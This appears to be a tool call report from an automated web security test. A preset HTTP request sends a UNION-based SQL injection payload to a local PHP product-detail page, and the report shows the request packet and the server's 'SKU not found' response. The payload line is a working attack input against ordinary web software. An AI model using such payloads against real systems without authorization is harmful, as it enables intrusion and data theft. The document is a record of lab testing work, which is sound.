# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-7
- **Identifier**: test_sku_product_detail_id_sql
- **Call ID**: 3EyqfhrBFTJFfgAwTfS0Mll27WT

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
https: auto
method: GET
query-params: id=1' AND 1=2 UNION SELECT 1,2,3,4,5--
redirect-times: 3
show-request: "yes"
timeout: 10
url: http://127.0.0.1:8081/sku_product_detail.php
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:8081/sku_product_detail.php)
[info] request packet (242 bytes):
GET /sku_product_detail.php?id=1%27+AND+1%3D2+UNION+SELECT+1%2C2%2C3%2C4%2C5-- HTTP/1.1
Host: 127.0.0.1:8081
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36


[info] remote 127.0.0.1:8081 is open
[info] dns: 91ns, connect: 224.41µs, server: 21.260584ms, total: 22.216415ms
[info] response: HTTP/1.1 200 OK (body size: 198)
[info] request packet [size:242] saved to /home/djx/yakit-projects/temp/http-request-3478362715.txt
[info] response packet [size:396] saved to /home/djx/yakit-projects/temp/http-response-1026550200.txt
[info] response packet (396 bytes):
HTTP/1.1 200 OK
Date: Thu, 11 Jun 2026 07:01:01 GMT
Server: Apache/2.4.56 (Debian)
X-Powered-By: PHP/8.0.30
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 198

<!DOCTYPE html>
<html>
<head>
    <title>SKU Detail</title>
</head>
<body>
    <h1>SKU Detail</h1>
            <p>SKU not found.</p>
        <p><a href="sku_system.php">Back</a></p>
</body>
</html>

``````````

## STDERR

(empty)
